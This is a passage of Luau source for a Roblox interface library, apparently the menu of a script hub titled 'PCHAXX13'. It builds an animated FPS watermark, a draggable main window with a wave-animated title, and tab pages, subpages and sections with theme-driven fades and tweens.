                    Parent = Items["Holder"].Instance,
                    Name = "\0",
                    VerticalAlignment = Enum.VerticalAlignment.Center,
                    FillDirection = Enum.FillDirection.Horizontal,
                    Padding = UDimNew(0, 6),
                    SortOrder = Enum.SortOrder.LayoutOrder
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Holder"].Instance,
                    Name = "\0",
                    PaddingRight = UDimNew(0, 8),
                    PaddingLeft = UDimNew(0, 8)
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Inactive Text"},
                    Parent = Items["Holder"].Instance,
                    Name = "\0",
                    FontFace = Library.TitleFont,
                    RichText = true,
                    TextColor3 = Library.Theme["Inactive Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Name,
                    BorderSizePixel = 0,
                    BackgroundTransparency = 1,
                    AutomaticSize = Enum.AutomaticSize.XY,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Text"].Instance,
                    Name = "\0",
                    PaddingBottom = UDimNew(0, 2)
                })
            end

            Items["Watermark"]:MakeDraggable()

            local Title = "PCHAXX13"
            local Plain = ""

            local Visible = false
            local Fading = false
            local Pending = nil

            local WaveWidth = 5
            local WaveSpeed = 5.5

            local Fps, Frames, LastTick = 60, 0, os.clock()
            local White = FromRGB(255, 255, 255)

            local BuildPlain = function()
                Plain = StringFormat("%s | %d fps | %s | %s", Title, Fps, os.date("%d/%m/%Y"), os.date("%H:%M"))
            end

            BuildPlain()

            local LastWaveDraw = 0
            Library:Connect(RunService.RenderStepped, function()
                LPH_ATTRIBUTES(VM(NONE))
                local Now = os.clock()
                Frames += 1

                if Now - LastTick >= 0.5 then
                    Fps = MathFloor(Frames / (Now - LastTick) + 0.5)
                    Frames = 0
                    LastTick = Now
                    BuildPlain()
                end

                if not Visible and not Fading then
                    return
                end

                -- PERF: redraw the rich-text wave at ~30 fps instead of every frame
                if Now - LastWaveDraw < 1 / 30 then
                    return
                end
                LastWaveDraw = Now

                local Count = #Plain
                local Accent = Library.Theme.Accent
                local Center = (Now * WaveSpeed) % (Count + WaveWidth * 2) - WaveWidth
                local Parts = { }

                for Index = 1, Count do
                    local Strength = MathClamp(1 - math.abs(Index - Center) / (WaveWidth / 2), 0, 1)
                    Strength = Strength * Strength * (3 - 2 * Strength)

                    Parts[Index] = Library:ToRich(Plain:sub(Index, Index), White:Lerp(Accent, Strength))
                end

                Items["Text"].Instance.Text = TableConcat(Parts)
            end)

            local ApplyFade

            ApplyFade = function(Bool)
                local Frame = Items["Watermark"].Instance

                Fading = true
                Visible = Bool

                if Bool then
                    Frame.Visible = true
                end

                local Descendants = Frame:GetDescendants()
                TableInsert(Descendants, Frame)

                local NewTween

                for Index, Value in Descendants do
                    local TransparencyProperty = Tween:GetProperty(Value)

                    if not TransparencyProperty then
                        continue
                    end

                    if type(TransparencyProperty) == "table" then
                        for _, Property in TransparencyProperty do
                            NewTween = Tween:FadeItem(Value, Property, Bool, Library.FadeSpeed)
                        end
                    else
                        NewTween = Tween:FadeItem(Value, TransparencyProperty, Bool, Library.FadeSpeed)
                    end
                end

                local Finish = function()
                    Fading = false

                    if not Visible then
                        Frame.Visible = false
                    end

                    local Next = Pending
                    Pending = nil

                    if Next ~= nil and Next ~= Visible then
                        ApplyFade(Next)
                    end
                end

                if NewTween then
                    NewTween.Tween.Completed:Connect(Finish)
                else
                    Finish()
                end
            end

            function Watermark:SetText(Text)
                Title = tostring(Text)
                BuildPlain()
            end

            function Watermark:SetVisibility(Bool)
                if Fading then
                    Pending = Bool
                    return
                end

                if Bool == Visible then
                    return
                end

                ApplyFade(Bool)
            end

            Items["Watermark"].Instance.Visible = false
            ApplyFade(true)

            return Watermark
        end

        Library.Window = function(self, Data)
            Data = Data or { }

            local Window = {
                Logo = Data.Logo or Data.logo or "rbxassetid://90459883253339",
                Build = Data.Build or Data.build or "live",

                Pages = { },
                Items = { },
                IsOpen = false
            }

            local Items = { } do
                Items["MainFrame"] = Instances:Create("Frame", {
                    Parent = Library.Holder.Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0.5, 0.5),
                    Position = UDim2New(0.5, 0, 0.5, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 760, 0, 720),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Background"],
                    Theme = {BackgroundColor3 = "Background"}
                })

                Items["MainFrame"]:MakeDraggable()
                Items["MainFrame"]:MakeResizeable(Vector2New(620, 400), Vector2New(9999, 9999), {Thickness = 4})

                do
                    local Frame = Items["MainFrame"].Instance
                    Frame:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
                        Library.LastInteract = os.clock()
                        Library.SnapPendingAll = Library.PixelSnap == true
                    end)
                end

                do
                    local Frame, Snapping = Items["MainFrame"].Instance, false
                    local SnapMain = function()
                        if Snapping then return end
                        local Abs = Frame.AbsolutePosition
                        local DX, DY = MathFloor(Abs.X + 0.5) - Abs.X, MathFloor(Abs.Y + 0.5) - Abs.Y
                        if DX > 0.001 or DX < -0.001 or DY > 0.001 or DY < -0.001 then
                            Snapping = true
                            local Pos = Frame.Position
                            Frame.Position = UDim2New(Pos.X.Scale, Pos.X.Offset + DX, Pos.Y.Scale, Pos.Y.Offset + DY)
                            Snapping = false
                        end
                    end
                    Frame:GetPropertyChangedSignal("AbsoluteSize"):Connect(SnapMain)
                end

                Instances:Create("UIStroke", {
                    Parent = Items["MainFrame"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    Theme = {Color = "Outline"}
                })

                Instances:Create("UIStroke", {
                    Parent = Items["MainFrame"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1),
                    Theme = {Color = "Border"}
                })

                Items["Bottom"] = Instances:Create("Frame", {
                    Parent = Items["MainFrame"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0, 1),
                    Position = UDim2New(0, 0, 1, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 25),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Inline"],
                    Theme = {BackgroundColor3 = "Inline"}
                })

                Instances:Create("Frame", {
                    Parent = Items["Bottom"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 1),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Outline"],
                    Theme = {BackgroundColor3 = "Outline"}
                })

                Items["BuildText"] = Instances:Create("TextLabel", {
                    Parent = Items["Bottom"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    RichText = true,
                    TextColor3 = Library.Theme["Inactive Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "build: "..Window.Build,
                    Size = UDim2New(0, 0, 0, 15),
                    AnchorPoint = Vector2New(0, 0.5),
                    BorderSizePixel = 0,
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 8, 0.5, -1),
                    AutomaticSize = Enum.AutomaticSize.X,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255),
                    Theme = {TextColor3 = "Inactive Text"}
                })

                Items["Top"] = Instances:Create("Frame", {
                    Parent = Items["MainFrame"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 46),
                    BorderSizePixel = 0,
                    ClipsDescendants = true,
                    BackgroundColor3 = Library.Theme["Inline"],
                    Theme = {BackgroundColor3 = "Inline"}
                })

                Items["Logo"] = Instances:Create("TextLabel", {
                    Parent = Items["Top"].Instance,
                    Name = "\0",
                    FontFace = Library.TitleFont,
                    TextColor3 = Library.Theme["Accent"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    TextSize = 13,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    AnchorPoint = Vector2New(0, 0.5),
                    Size = UDim2New(0, 0, 0, 16),
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 14, 0.5, -1),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })  Items["Logo"]:AddToTheme({TextColor3 = "Accent"})

                Items["Logo"].Instance.Text = ""

                Items["TopLine"] = Instances:Create("Frame", {
                    Parent = Items["Top"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0, 1),
                    Position = UDim2New(0, 0, 1, 0),
                    Size = UDim2New(1, 0, 0, 2),
                    ZIndex = 2,
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Accent"],
                    Theme = {BackgroundColor3 = "Accent"}
                })

                Instances:Create("ImageLabel", {
                    Theme = {ImageColor3 = "Glow"},
                    Parent = Items["TopLine"].Instance,
                    Name = "\0",
                    ImageColor3 = Library.Theme["Glow"],
                    ScaleType = Enum.ScaleType.Slice,
                    ImageTransparency = Library.GlowTransparency,
                    Size = UDim2New(1, 25, 1, 25),
                    AnchorPoint = Vector2New(0.5, 0.5),
                    Image = "http://www.roblox.com/asset/?id=18245826428",
                    BackgroundTransparency = 1,
                    Position = UDim2New(0.5, 0, 0.5, 0),
                    BorderSizePixel = 0,
                    SliceCenter = Rect.new(Vector2.new(21, 21), Vector2.new(79, 79))
                })

                Items["SubPages"] = Instances:Create("Frame", {
                    Parent = Items["Top"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    AnchorPoint = Vector2New(1, 0),
                    BackgroundTransparency = 1,
                    Position = UDim2New(1, 0, 0, 0),
                    Size = UDim2New(0, 0, 1, 0),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIPadding", {
                    Parent = Items["SubPages"].Instance,
                    Name = "\0",
                    PaddingRight = UDimNew(0, 12),
                    PaddingLeft = UDimNew(0, 12)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["SubPages"].Instance,
                    Name = "\0",
                    VerticalAlignment = Enum.VerticalAlignment.Center,
                    FillDirection = Enum.FillDirection.Horizontal,
                    Padding = UDimNew(0, 20),
                    SortOrder = Enum.SortOrder.LayoutOrder
                })

                Items["Side"] = Instances:Create("Frame", {
                    Parent = Items["MainFrame"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 0, 0, 46),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 74, 1, -71),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["PageHolder"] = Instances:Create("Frame", {
                    Parent = Items["Side"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 0, 0, 13),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 1, -13),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("Frame", {
                    Parent = Items["Side"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(1, 0),
                    Position = UDim2New(1, 0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 1, 1, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(0, 0, 0) -- left sidebar divider: always black
                })

                Window.Items = Items
                Library.MainFrame = Items["MainFrame"]
            end

            do
                local TitleText = tostring(Data.Title or Data.title or Data.Name or Data.name or "pchaxx13")
                local OffsetX = 14
                local LetterWidth = 8
                local WaveHeight = 3
                local WaveSpeed = 2.5
                local WaveSpacing = 0.25
                local Letters = { }

                for Index = 1, #TitleText do
                    local LetterX = OffsetX + ((Index - 1) * LetterWidth)

                    local NewLetter = Instances:Create("TextLabel", {
                        Theme = {TextColor3 = "Accent"},
                        Parent = Items["Top"].Instance,
                        Name = "\0",
                        FontFace = Library.TitleFont,
                        TextColor3 = Library.Theme["Accent"],
                        BorderColor3 = FromRGB(0, 0, 0),
                        Text = TitleText:sub(Index, Index),
                        TextSize = 13,
                        AnchorPoint = Vector2New(0, 0.5),
                        Size = UDim2New(0, LetterWidth, 0, 16),
                        Position = UDim2New(0, LetterX, 0.5, -1),
                        BackgroundTransparency = 1,
                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })

                    Letters[Index] = {Instance = NewLetter.Instance, X = LetterX}
                end

                Window.TitleLetters = Letters
                local TitleShift = 0

                function Window:SetTitleFont(Name)
                    local NewFont = Library:GetTitleFont(Name)
                    if not NewFont then
                        return false
                    end

                    Library.TitleFontName = Name
                    TitleShift = (Name == "Ubuntu Bold" or Name == "Ubuntu") and 1 or 0

                    local NewSize = 13 + (Library.UIFontSizeDelta[Name] or 0)
                    for _, Value in Letters do
                        Value.Instance.FontFace = NewFont
                        Value.Instance.TextSize = NewSize
                        Value.Instance.AutomaticSize = Enum.AutomaticSize.X
                    end

                    task.spawn(function()
                        task.wait(0.15)

                        local CursorX = OffsetX
                        for _, Value in Letters do
                            local Width = Value.Instance.TextBounds.X
                            if Width <= 0 then
                                Width = LetterWidth
                            end

                            Value.Instance.AutomaticSize = Enum.AutomaticSize.None
                            Value.Instance.Size = UDim2New(0, Width, 0, 16)
                            Value.X = CursorX
                            CursorX += Width + 1
                        end
                    end)

                    return true
                end

                Library:Connect(RunService.RenderStepped, function()
                    LPH_ATTRIBUTES(VM(NONE))
                    if not Items["MainFrame"].Instance.Visible then
                        return
                    end

                    local Tick = os.clock()

                    for Index, Value in Letters do
                        local WaveY = math.sin((Tick * WaveSpeed) - (Index * WaveSpacing)) * WaveHeight
                        Value.Instance.Position = UDim2New(0, Value.X, 0.5, -1 + TitleShift + WaveY)
                    end
                end)
            end

            local Debounce = false

            function Window:SetCenter()

                Items["MainFrame"].Instance.AnchorPoint = Vector2New(0.5, 0.5)
                Items["MainFrame"].Instance.Position = UDim2New(0.5, 0, 0.5, 0)
            end

            function Window:SetOpen(Bool)
                for Index, Value in Library.OpenFrames do
                    Value:SetOpen(false)
                end

                if Debounce then
                    return
                end

                Window.IsOpen = Bool

                Library.MenuOpen = Bool
                if Bool and Library.KeyList then Library.KeyList:UpdateSize() end
                if Library.PlayerListObj then Library.PlayerListObj:Apply() end
                if Library.LuaObj then Library.LuaObj:Apply() end
                if Library.QueueRefreshText then Library:QueueRefreshText() end
                if Library.PreviewObj then Library.PreviewObj:Apply() end
                if Library.ThemeObj then Library.ThemeObj:Apply() end
                if Library.SettingsObj then Library.SettingsObj:Apply() end

                Debounce = true

                if Window.IsOpen then
                    Items["MainFrame"].Instance.Visible = true
                end

                local Descendants = Items["MainFrame"].Instance:GetDescendants()
                TableInsert(Descendants, Items["MainFrame"].Instance)

                local NewTween

                for Index, Value in Descendants do
                    local TransparencyProperty = Tween:GetProperty(Value)

                    if not TransparencyProperty then
                        continue
                    end

                    if type(TransparencyProperty) == "table" then
                        for _, Property in TransparencyProperty do
                            NewTween = Tween:FadeItem(Value, Property, Bool, Library.FadeSpeed)
                        end
                    else
                        NewTween = Tween:FadeItem(Value, TransparencyProperty, Bool, Library.FadeSpeed)
                    end
                end

                NewTween.Tween.Completed:Connect(function()
                    Debounce = false
                    Items["MainFrame"].Instance.Visible = Window.IsOpen

                    if Library.KeyList then
                        Library.KeyList:UpdateSize()
                    end
                end)
            end

            Library:Connect(UserInputService.InputBegan, function(Input)
                if tostring(Input.KeyCode) == Library.MenuKeybind or tostring(Input.UserInputType) == Library.MenuKeybind then
                    Window:SetOpen(not Window.IsOpen)
                end
            end)

            Window:SetCenter()
            task.wait()
            Window:SetOpen(true)
            return setmetatable(Window, Library)
        end

        Library.Page = function(self, Data)
            Data = Data or { }

            -- If an Icon id is given, use it. Otherwise use the automatic icon for this tab slot.
            local TabIcon = Data.Icon or Data.icon

            if TabIcon == nil then
                local AutoIcon = Library.TabIcons[#self.Pages + 1]
                if AutoIcon then
                    TabIcon = Library:GetIcon(AutoIcon)
                end
            elseif type(TabIcon) == "string" and Library.Icons[TabIcon] then
                TabIcon = Library:GetIcon(TabIcon)
            end

            local Page = {
                Window = self,

                Icon = TabIcon or "rbxassetid://86962395649126",

                Items = { },
                SubPages = { },
                Active = false
            }

            local Items = { } do
                Items["Inactive"] = Instances:Create("TextButton", {
                    Parent = Page.Window.Items["SubPages"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    BackgroundTransparency = 1,
                    Size = UDim2New(0, 20, 0, 20),
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Icon"] = Instances:Create("ImageLabel", {
                    Parent = Items["Inactive"].Instance,
                    Name = "\0",
                    ImageColor3 = Library.Theme["Inactive Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Image = Page.Icon,
                    ScaleType = Enum.ScaleType.Fit,
                    AnchorPoint = Vector2New(0.5, 0.5),
                    Position = UDim2New(0.5, 0, 0.5, 0),
                    BackgroundTransparency = 1,
                    Size = UDim2New(0, 20, 0, 20),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })  Items["Icon"]:AddToTheme({ImageColor3 = function()
                    return Library.Theme["Inactive Text"]
                end})

                Items["PageContent"] = Instances:Create("Frame", {
                    Parent = Library.UnusedHolder.Instance,
                    Name = "\0",
                    Visible = false,
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 75, 0, 45),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -75, 1, -70),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["SubPages"] = Instances:Create("Frame", {
                    Parent = Page.Window.Items["PageHolder"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    Visible = false,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 1, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["SubPages"].Instance,
                    Name = "\0",
                    SortOrder = Enum.SortOrder.LayoutOrder
                })

                Items["Inactive"]:OnHover(function()
                    if Page.Active then return end
                    Items["Icon"]:Tween(nil, {ImageColor3 = Library.Theme["Text"]})
                end)

                Items["Inactive"]:OnHoverLeave(function()
                    if Page.Active then return end
                    Items["Icon"]:Tween(nil, {ImageColor3 = Library.Theme["Inactive Text"]})
                end)

                Page.Items = Items
            end

            local Debounce = false

            function Page:Turn(Bool)
                local Was = Page.Active
                Page.Active = Bool

                Items["PageContent"].Instance.Visible = Bool
                Items["PageContent"].Instance.Parent = Bool and Page.Window.Items["MainFrame"].Instance or Library.UnusedHolder.Instance
                if Bool and Library.QueueRefreshText then Library:QueueRefreshText() end

                if Bool and not Was then
                    Library:FadeContent(Items["PageContent"].Instance, 0.30)

                    local Content = Items["PageContent"].Instance
                    Content.Position = UDim2New(0, 75 + 45, 0, 45)
                    TweenService:Create(Content, TweenInfo.new(0.7, Enum.EasingStyle.Exponential, Enum.EasingDirection.Out), {
                        Position = UDim2New(0, 75, 0, 45)
                    }):Play()
                end
                Items["SubPages"].Instance.Visible = Bool

                if Page.Active then
                    Items["Icon"]:ChangeItemTheme({ImageColor3 = "Accent"})
                    Items["Icon"]:Tween(nil, {ImageColor3 = Library.Theme.Accent})
                else
                    Items["Icon"]:ChangeItemTheme({ImageColor3 = function()
                        return Library.Theme["Inactive Text"]
                    end})
                    Items["Icon"]:Tween(nil, {ImageColor3 = Library.Theme["Inactive Text"]})
                end
            end

            Items["Inactive"]:Connect("MouseButton1Down", function()
                for Index, Value in Page.Window.Pages do
                    Value:Turn(Value == Page)
                end
            end)

            if #Page.Window.Pages == 0 then
                Page:Turn(true)
            end

            TableInsert(Page.Window.Pages, Page)
            return setmetatable(Page, Library.Pages)
        end

        Library.Pages.SubPage = function(self, Data)
            Data = Data or { }

            local Page = {
                Window = self.Window,
                Page = self,

                Name = Data.Name or Data.name or "SubPage",
                Text = Data.Text or Data.text,
                IconSize = Data.IconSize or Data.iconsize or 18,
                Icon = Data.Icon or Data.icon or Library.SubIcons[#self.SubPages + 1] or "rbxassetid://86962395649126",
                Items = { },
                Active = false
            }

            local Items = { } do
                Items["Inactive"] = Instances:Create("TextButton", {
                    Parent = Page.Page.Items["SubPages"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    BackgroundTransparency = 1,
                    Size = UDim2New(1, 0, 0, 49),
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Accent1"] = Instances:Create("Frame", {
                    Parent = Items["Inactive"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    Size = UDim2New(0, 1, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    AnchorPoint = Vector2New(0, 0.5),
                    Position = UDim2New(0, 0, 0.5, 0),
                    ZIndex = 2,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(166, 147, 243)
                })  Items["Accent1"]:AddToTheme({BackgroundColor3 = "Accent"})

                Items["Accent2"] = Instances:Create("Frame", {
                    Parent = Items["Inactive"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 1, 0.5, 0),
                    AnchorPoint = Vector2New(0, 0.5),
                    Size = UDim2New(0, 1, 0, 0),
                    ZIndex = 2,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(110, 97, 161)
                })  Items["Accent2"]:AddToTheme({BackgroundColor3 = "Dark Accent"})

                local ColorProp = Page.Text and "TextColor3" or "ImageColor3"
                Page.ColorProp = ColorProp

                if Page.Text then
                    Items["Icon"] = Instances:Create("TextLabel", {
                        Parent = Items["Inactive"].Instance,
                        Name = "\0",
                        FontFace = Library.SectionTitleFont,
                        Text = Page.Text,
                        TextSize = Data.TextSize or 16,
                        TextColor3 = Library.Theme["Inactive Text"],
                        BorderColor3 = FromRGB(0, 0, 0),
                        AnchorPoint = Vector2New(0.5, 0.5),
                        Size = UDim2New(1, 0, 0, 20),
                        BackgroundTransparency = 1,
                        Position = UDim2New(0.5, 0, 0.5, 0),
                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })  Items["Icon"]:AddToTheme({TextColor3 = function()
                        return Library.Theme["Inactive Text"]
                    end})
                else
                    Items["Icon"] = Instances:Create("ImageLabel", {
                        Parent = Items["Inactive"].Instance,
                        Name = "\0",
                        ImageColor3 = Library.Theme["Inactive Text"],
                        ScaleType = Enum.ScaleType.Fit,
                        BorderColor3 = FromRGB(0, 0, 0),
                        Image = Page.Icon,
                        AnchorPoint = Vector2New(0.5, 0.5),
                        Size = UDim2New(0, Page.IconSize, 0, Page.IconSize),
                        BackgroundTransparency = 1,
                        Position = UDim2New(0.5, 0, 0.5, 0),
                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })  Items["Icon"]:AddToTheme({ImageColor3 = function()
                        return Library.Theme["Inactive Text"]
                    end})
                end

                Items["Background"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Hovered Element"},
                    Parent = Items["Inactive"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 1, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Hovered Element"]
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Background"].Instance,
                    Name = "\0",
                    Transparency = NumSequence{NumSequenceKeypoint(0, 0.956250011920929), NumSequenceKeypoint(0.06, 0.9750000238418579), NumSequenceKeypoint(0.739, 1), NumSequenceKeypoint(1, 1)}
                })

                Items["PageContent"] = Instances:Create("Frame", {
                    Parent = Library.UnusedHolder.Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 1, 0),
                    BorderSizePixel = 0,
                    Visible = false,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIPadding", {
                    Parent = Items["PageContent"].Instance,
                    Name = "\0",
                    PaddingTop = UDimNew(0, 15),
                    PaddingBottom = UDimNew(0, 15),
                    PaddingRight = UDimNew(0, 15),
                    PaddingLeft = UDimNew(0, 15)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["PageContent"].Instance,
                    Name = "\0",
                    FillDirection = Enum.FillDirection.Horizontal,
                    HorizontalFlex = Enum.UIFlexAlignment.Fill,
                    Padding = UDimNew(0, 15),
                    SortOrder = Enum.SortOrder.LayoutOrder,
                    VerticalFlex = Enum.UIFlexAlignment.Fill
                })

                Items["Inactive"]:OnHover(function()
                    if Page.Active then return end
                    Items["Background"]:Tween(nil, {BackgroundTransparency = 0})
                end)

                Items["Inactive"]:OnHoverLeave(function()
                    if Page.Active then return end
                    Items["Background"]:Tween(nil, {BackgroundTransparency = 1})
                end)

                Page.Items = Items
            end

            local Debounce = false

            local ColorProp = Page.ColorProp

            function Page:Turn(Bool)
                local Was = Page.Active
                Page.Active = Bool

                Items["PageContent"].Instance.Visible = Bool
                Items["PageContent"].Instance.Parent = Bool and Page.Page.Items["PageContent"].Instance or Library.UnusedHolder.Instance
                if Bool and Library.QueueRefreshText then Library:QueueRefreshText() end

                if Bool and not Was then
                    Library:FadeContent(Items["PageContent"].Instance, 0.10)
                end

                if Page.Active then
                    Items["Icon"]:ChangeItemTheme({[ColorProp] = "Accent"})
                    Items["Icon"]:Tween(nil, {[ColorProp] = Library.Theme.Accent})
                    Items["Accent1"]:Tween(TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {BackgroundTransparency = 0, Size = UDim2New(0, 1, 1, 0)})
                    Items["Accent2"]:Tween(TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {BackgroundTransparency = 0, Size = UDim2New(0, 1, 1, 0)})
                    Items["Background"]:Tween(nil, {BackgroundTransparency = 0})
                else
                    Items["Icon"]:ChangeItemTheme({[ColorProp] = function()
                        return Library.Theme["Inactive Text"]
                    end})
                    Items["Icon"]:Tween(nil, {[ColorProp] = Library.Theme["Inactive Text"]})
                    Items["Accent1"]:Tween(TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {BackgroundTransparency = 1, Size = UDim2New(0, 1, 0, 0)})
                    Items["Accent2"]:Tween(TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {BackgroundTransparency = 1, Size = UDim2New(0, 1, 0, 0)})
                    Items["Background"]:Tween(nil, {BackgroundTransparency = 1})
                end
            end

            Items["Inactive"]:Connect("MouseButton1Down", function()
                for Index, Value in Page.Page.SubPages do
                    Value:Turn(Value == Page)
                end
            end)

            if #Page.Page.SubPages == 0 then
                Page:Turn(true)
            end

            TableInsert(Page.Page.SubPages, Page)
            return setmetatable(Page, Library.Pages)
        end

        Library.Pages.Section = function(self, Data)
            Data = Data or { }

            local Section = {
                Window = self.Window,
                Page = self,

                Name = Data.Name or Data.name or "Section",

                Items = { }
            }

            local Items = { } do
                Items["Outline"] = Instances:Create("Frame", {
                    Parent = Section.Page.Items["PageContent"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 100, 0, 125),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Inline"],
                    Theme = {BackgroundColor3 = "Inline"}
                })

                Instances:Create("UIStroke", {
                    Parent = Items["Outline"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    Theme = {Color = "Outline"}
                })

                Instances:Create("UIStroke", {
                    Parent = Items["Outline"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1),
                    Theme = {Color = "Border"}
                })

                Items["Background"] = Instances:Create("Frame", {
                    Parent = Items["Outline"].Instance,
                    Name = "\0",
                    Position = UDim2New(0, 1, 0, 1),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -2, 1, -2),
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Header"] = Instances:Create("Frame", {
                    Parent = Items["Background"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    BackgroundTransparency = 1,
                    Size = UDim2New(1, 0, 0, Library.SectionHeader),
                    BorderSizePixel = 0,
                    ZIndex = 2,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Parent = Items["Outline"].Instance,
                    Name = "\0",
                    FontFace = Library.SectionTitleFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Section.Name,
                    ZIndex = 5,
